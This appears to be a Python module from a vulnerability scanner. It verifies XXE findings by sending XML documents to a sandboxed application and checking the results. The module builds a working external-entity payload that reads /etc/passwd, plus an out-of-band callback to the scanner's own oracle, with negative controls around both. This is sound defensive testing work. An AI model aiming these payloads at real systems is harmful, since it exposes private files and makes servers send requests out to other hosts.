"""XXE family verifier (verifier id ``xxe``, family ``xxe``).

Sinks: request data parsed as XML by a parser that resolves *external* entities - ``xml.sax`` /
``xml.dom.pulldom`` / ``xml.dom.minidom`` driven by a parser whose ``external-general-entities`` feature the code
enables, and lxml parsers (``etree.fromstring`` / ``XML`` / ``parse``) unless the code turns entity resolution off.
Python's expat does not load external general entities by default (since 3.7.1) and lxml 5 resolves only internal
ones by default: a parser the code does not configure is reported with the reason and not attempted.

How a plan is chosen
    1. ``file`` (in band): a document whose external entity names ``file:///etc/passwd``.  Oracle
       ``distinctive-system`` (the response carries ``root:x:0:0:root:``, as the path verifier's system read), with
       two negative controls: the same document whose entity is *internal* text (entity support alone gives
       nothing) and an external entity naming a sandbox file that does not exist (the content comes from the file).
    2. ``callback`` (out of band, for a parser whose result is not reflected): the external entity names the
       isolated oracle (``<oracle>/cb/<token>``).  Oracle ``http-callback``; the negative control is the
       internal-entity document, during which the oracle must receive nothing.

Invariants
    * Read-only: the only file named is ``/etc/passwd`` of the sandbox (or a missing path); the only URL is the
      sandbox's own oracle.  No entity expansion bomb, nothing written.
    * Every document carries this run's token, so the probe binds the parse call to the request.

Python 3.9 compatible.
"""
from __future__ import annotations

import posixpath
import re
from typing import Any, Dict, List, Optional
from urllib.parse import urlsplit

from pyspector.verify.families.base import (
    EvalContext,
    EvalOutcome,
    FamilyVerifier,
    PlanContext,
    legitimate_control,
    negative_control,
    new_plan,
)
from pyspector.verify.models import ExploitPlan, OracleEvidence, OracleSpec

ORACLE_FILE = "distinctive-system"
ORACLE_CALLBACK = "http-callback"
SYSTEM_PATH = "/etc/passwd"
EXPECTED = "root:x:0:0:root:"

_SAX_FAMILY = re.compile(r"(?:^|\.)(?:pulldom|minidom|sax)\.(?:parse|parseString)$|^(?:parse|parseString)$")
_LXML = re.compile(r"(?:^|\.)(?:etree|objectify)\.(?:fromstring|XML|parse|XMLID|iterparse)$")
_EXTERNAL_ON = re.compile(r"setFeature\(\s*(?:\w+\.)?(?:feature_external_ges|['\"]http://xml\.org/sax/features/"
                          r"external-general-entities['\"])\s*,\s*(?:True|1)\s*\)")
_LXML_OFF = re.compile(r"resolve_entities\s*=\s*False|defusedxml")


def document(token: str, entity: str) -> str:
    """An XML document whose root text is the run token followed by entity ``x``, declared as ``entity``."""
    return ('<?xml version="1.0"?>\n<!DOCTYPE r [<!ENTITY x %s>]>\n<r>%s &x;</r>' % (entity, token))


def external(uri: str) -> str:
    return 'SYSTEM "%s"' % uri


def internal(text: str) -> str:
    return '"%s"' % text


def parser_resolves_external(call: str, source: Optional[str]) -> Optional[str]:
    """``None`` when the parser of ``call`` may resolve external entities, else why it does not."""
    name = re.sub(r"\s+", "", call or "")
    text = source or ""
    if _LXML.search(name):
        if _LXML_OFF.search(text):
            return "the lxml parser is configured not to resolve entities"
        return None
    if _SAX_FAMILY.search(name) or "sax" in name or "dom" in name:
        if _EXTERNAL_ON.search(text):
            return None
        return ("the parser does not enable external general entities (Python's expat does not load them by "
                "default)")
    return "%s is not an XML parser that resolves external entities" % call


class XxeVerifier(FamilyVerifier):
    id = "xxe"
    families = ("xxe",)
    oracle_kinds = (ORACLE_FILE, ORACLE_CALLBACK)

    def build_plans(self, ctx: PlanContext) -> List[ExploitPlan]:
        loc = ctx.descriptor.sink.location
        why = parser_resolves_external(ctx.descriptor.sink.call,
                                       ctx.read_project_file(loc.file or ctx.descriptor.file_path))
        if why:
            ctx.notes.append(why)
            return []
        plans: List[ExploitPlan] = []
        for variant in ctx.variants():
            for build in (self._file_plan, self._callback_plan):
                if len(plans) >= ctx.limit:
                    return plans
                plan = build(ctx, variant)
                if plan is not None:
                    plans.append(plan)
        if not plans and not ctx.notes:
            ctx.notes.append("no request variant can carry an XML document for this route")
        return plans

    def _file_plan(self, ctx: PlanContext, variant: str) -> Optional[ExploitPlan]:
        factory = ctx.canary_factory
        token = factory.token("xxe").token
        missing_token = factory.token("ctl").token
        inline_token = factory.token("ctl").token
        missing = "/etc/pyspector-%s-missing" % missing_token
        value = document(token, external("file://" + SYSTEM_PATH))
        try:
            malicious = ctx.request(value, variant)
            inline = negative_control(ctx, document(inline_token, internal("pyspector-" + inline_token)), variant,
                                      name="negative")
            absent = negative_control(ctx, document(missing_token, external("file://" + missing)), variant,
                                      name="negative-missing-file")
            legit = legitimate_control(ctx, '<?xml version="1.0"?>\n<r>pyspector</r>', variant,
                                       expect_status=self.legitimate_expect())
        except Exception as exc:  # the adapter cannot express this variant for the route
            ctx.notes.append("variant %r skipped: %s" % (variant, exc))
            return None
        view = {"mode": "read-system", "expected": EXPECTED, "system_path": SYSTEM_PATH}
        oracle = OracleSpec(kind=ORACLE_FILE, params={
            "tokens": [token, inline_token, missing_token], **view, "value": value,
            "controls": {"negative": dict(view, tokens=[inline_token]),
                         "negative-missing-file": dict(view, tokens=[missing_token], target_path=missing)},
        })
        return new_plan(ctx, verifier=self, request=malicious, oracle=oracle, controls=[inline, absent, legit],
                        shape={"payload": "external-file-entity", "variant": variant})

    def _callback_plan(self, ctx: PlanContext, variant: str) -> Optional[ExploitPlan]:
        if not ctx.oracle_url:
            return None
        parts = urlsplit(ctx.oracle_url)
        if parts.scheme not in ("http", "https") or not parts.netloc:
            return None
        factory = ctx.canary_factory
        token = factory.token("xxe").token
        inline_token = factory.token("ctl").token
        url = "%s://%s%s" % (parts.scheme, parts.netloc, posixpath.join(parts.path or "/", "cb", token))
        value = document(token, external(url))
        try:
            malicious = ctx.request(value, variant)
            inline = negative_control(ctx, document(inline_token, internal("pyspector-" + inline_token)), variant)
            legit = legitimate_control(ctx, '<?xml version="1.0"?>\n<r>pyspector</r>', variant,
                                       expect_status=self.legitimate_expect())
        except Exception as exc:
            ctx.notes.append("variant %r skipped: %s" % (variant, exc))
            return None
        oracle = OracleSpec(kind=ORACLE_CALLBACK, params={
            "tokens": [token], "oracle_url": ctx.oracle_url, "callback": url, "value": value,
            "controls": {"negative": {"tokens": [inline_token]}},
        })
        return new_plan(ctx, verifier=self, request=malicious, oracle=oracle, controls=[inline, legit],
                        shape={"payload": "external-callback-entity", "variant": variant})

    def legitimate_expect(self) -> Optional[List[int]]:
        return None

    # -- presentation ------------------------------------------------------------------------
    def explain(self, plan: ExploitPlan) -> Optional[str]:
        from pyspector.verify.presentation import field_carrying

        params = plan.oracle.params
        location, name = field_carrying(plan.request, str(params.get("value") or ""))
        where = "the %s%s" % (location, " `%s`" % name if name else "")
        if plan.oracle.kind == ORACLE_FILE:
            return ("%s carries an XML document whose DOCTYPE declares the external entity "
                    "`<!ENTITY x SYSTEM \"file://%s\">` and uses it (`&x;`): a parser that resolves external entities "
                    "replaces it with the file's content" % (where, SYSTEM_PATH))
        return ("%s carries an XML document whose external entity names the sandbox's isolated oracle (%s): a "
                "parser that resolves external entities fetches it" % (where, params.get("callback")))

    # -- evaluation ---------------------------------------------------------------------------
    def precheck(self, ctx: EvalContext) -> Optional[str]:
        if ctx.plan.oracle.kind == ORACLE_CALLBACK and ctx.control is None:
            token = (ctx.params.get("tokens") or [None])[0]
            if token and ctx.run.oracle_hits(token):
                return "oracle already recorded a hit for token %r before this attempt" % token
        return None

    def evaluate(self, ctx: EvalContext) -> EvalOutcome:
        if ctx.plan.oracle.kind == ORACLE_CALLBACK:
            return self._evaluate_callback(ctx)
        view = ctx.params if ctx.control is None else ctx.control_params()
        expected = str(view.get("expected") or EXPECTED)
        if ctx.control is None:
            obs = ctx.observation
            if obs is None or not obs.matched_planned_sink:
                return EvalOutcome(False, OracleEvidence(kind=ORACLE_FILE, observed=False,
                                                         detail="planned XML parse not observed for this request"))
        observed = any(expected.encode("utf-8") in (resp.body or b"") for resp in ctx.responses)
        detail = ("response contains content read from %s through the external entity" % SYSTEM_PATH if observed
                  else "response does not contain content of %s" % SYSTEM_PATH)
        return EvalOutcome(observed, OracleEvidence(kind=ORACLE_FILE, observed=observed, detail=detail,
                                                    data={"target": SYSTEM_PATH}))

    def _evaluate_callback(self, ctx: EvalContext) -> EvalOutcome:
        from pyspector.verify.families.ssrf import _hit_ts

        if ctx.control is not None:
            # the control document names no URL: any callback during its window is stray - except a late or
            # repeated fetch of the malicious document's own entity, which carries the malicious token
            start = ctx.request_ts or 0.0
            malicious = [str(t) for t in (ctx.params.get("tokens") or [])[:1]]
            stray = [h for h in ctx.run.oracle_hits() if _hit_ts(h) >= start
                     and not any(t and (h.get("token") == t or t in str(h.get("path") or "")) for t in malicious)]
            observed = bool(stray)
            detail = ("oracle received %d callback(s) during the negative control" % len(stray) if observed
                      else "oracle received no callback during the negative control")
            return EvalOutcome(observed, OracleEvidence(kind=ORACLE_CALLBACK, observed=observed, detail=detail,
                                                        data={"hits": len(stray)}))
        tokens = [str(t) for t in (ctx.params.get("tokens") or [])]
        if not tokens:
            return EvalOutcome(False, OracleEvidence(kind=ORACLE_CALLBACK, observed=False,
                                                     detail="no token recorded for this request"))
        after = (ctx.request_ts or 0.0) - 0.5
        recent = [h for h in ctx.run.oracle_hits(tokens[0]) if _hit_ts(h) >= after]
        observed = bool(recent)
        detail = ("oracle received %d callback(s) carrying token %s through the external entity"
                  % (len(recent), tokens[0]) if observed else "oracle received no callback carrying token %s"
                  % tokens[0])
        return EvalOutcome(observed, OracleEvidence(kind=ORACLE_CALLBACK, observed=observed, detail=detail,
                                                    data={"hits": len(recent)}))


VERIFIER = XxeVerifier()
